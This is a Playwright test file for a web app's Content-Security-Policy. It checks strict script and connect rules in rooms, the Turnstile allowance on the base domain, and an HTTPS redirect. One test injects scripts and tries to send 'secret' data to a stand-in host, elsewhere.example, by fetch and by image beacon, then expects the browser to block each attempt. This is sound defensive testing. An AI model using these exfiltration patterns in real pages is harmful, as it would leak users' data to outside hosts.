import type { Page } from '@playwright/test'
import { expect, test } from './support/fixtures.ts'
import { openRoom } from './support/flows.ts'
import { DEPLOYED, site } from './support/site.ts'

const TURNSTILE = 'https://challenges.cloudflare.com'

async function policyOf(page: Page, url: string): Promise<Map<string, string>> {
  const response = await page.goto(url)
  const policy = response!.headers()['content-security-policy']!
  return new Map(policy.split('; ').map((directive) => {
    const [name = '', ...sources] = directive.split(' ')
    return [
      name,
      sources.join(' '),
    ]
  }))
}

async function scriptsOf(page: Page): Promise<string[]> {
  return await page.evaluate(() => [...document.scripts].map(script => script.src || script.outerHTML))
}

test.describe('a page', () => {
  test('runs only our own scripts in a room, and Turnstile on the base domain', DEPLOYED, async ({ device }) => {
    const owner = await device()
    const room = await openRoom(owner, 'Strict')
    const inRoom = await policyOf(owner.page, room.url)
    expect(inRoom.get('default-src')).toBe(`'none'`)
    expect(inRoom.get('script-src')).toBe(`'self'`)
    expect(inRoom.get('connect-src')).toBe(`'self'`)
    expect(inRoom.get('frame-ancestors')).toBe(`'none'`)
    expect(inRoom.has('frame-src')).toBe(false)
    expect(await scriptsOf(owner.page)).toEqual([
      `${room.url}/recover.js`,
      expect.stringMatching(new RegExp(`^${room.url}/assets/[\\w-]+\\.js$`)),
    ])

    const onBase = await policyOf(owner.page, `${site.base}/`)
    expect(onBase.get('script-src')).toBe(`'self' ${TURNSTILE}`)
    expect(onBase.get('frame-src')).toBe(TURNSTILE)
    onBase.delete('frame-src')
    onBase.set('script-src', `'self'`)
    expect(onBase).toEqual(inRoom)
  })

  test('goes on to the encrypted address when it was opened without encryption', async ({ device }) => {
    test.skip(site.external, 'A deployed environment is encrypted already')
    const visitor = await device()
    await visitor.context.addInitScript(() => Object.defineProperty(window, 'isSecureContext', { value: false }))
    const next = visitor.page.waitForRequest(request => request.url().startsWith('https:'))
    await visitor.page.goto(`${site.base}/?openExternalBrowser=1`)
    expect((await next).url()).toBe(`${site.base.replace('http:', 'https:')}/?openExternalBrowser=1`)
  })

  test('keeps what was slipped into a room from running and from calling out', async ({ device, blocked }) => {
    const owner = await device()
    await openRoom(owner, 'Slipped in')
    const { page } = owner
    await page.route('https://elsewhere.example/**', route => route.fulfill({
      contentType: 'text/javascript',
      headers: { 'Access-Control-Allow-Origin': '*' },
      body: 'window.ran = true',
    }))
    const outcome = await page.evaluate(async () => {
      const inline = document.createElement('script')
      inline.textContent = 'window.ran = true'
      document.head.append(inline)
      const loaded = await new Promise((resolve) => {
        const script = document.createElement('script')
        script.src = 'https://elsewhere.example/script.js'
        script.onload = () => resolve(true)
        script.onerror = () => resolve(false)
        document.head.append(script)
      })
      const fetched = await fetch('https://elsewhere.example/collect', { method: 'POST', body: 'secret' }).then(() => true, () => false)
      const pictured = await new Promise((resolve) => {
        const image = new Image()
        image.onload = () => resolve(true)
        image.onerror = () => resolve(false)
        image.src = 'https://elsewhere.example/picture.png?secret'
      })
      return {
        ran: 'ran' in window,
        loaded,
        fetched,
        pictured,
      }
    })
    expect(outcome).toEqual({
      ran: false,
      loaded: false,
      fetched: false,
      pictured: false,
    })
    await expect.poll(() => blocked.map(what => what.split(' ')[0]).sort()).toEqual([
      'connect-src',
      'img-src',
      'script-src-elem',
      'script-src-elem',
    ])
    blocked.length = 0
  })
})
